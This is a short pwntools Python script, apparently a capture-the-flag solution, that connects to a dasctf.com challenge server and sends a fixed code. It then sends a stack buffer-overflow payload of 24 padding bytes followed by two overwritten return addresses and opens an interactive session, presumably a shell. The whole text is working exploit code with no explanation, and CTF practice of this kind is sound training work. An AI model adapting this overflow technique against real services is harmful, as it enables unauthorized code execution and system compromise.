from pwn import*
p=remote("5e5d9e537c97f2b79ade7f4c.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="5e5d9e537c97f2b79ade7f4c.tcp-ctf2.dasctf.com")
p.sendline(b'5201314')
payload=b'A'*24+p64(0x400561)+p64(0x4006e6)
p.sendline(payload)
p.interactive()
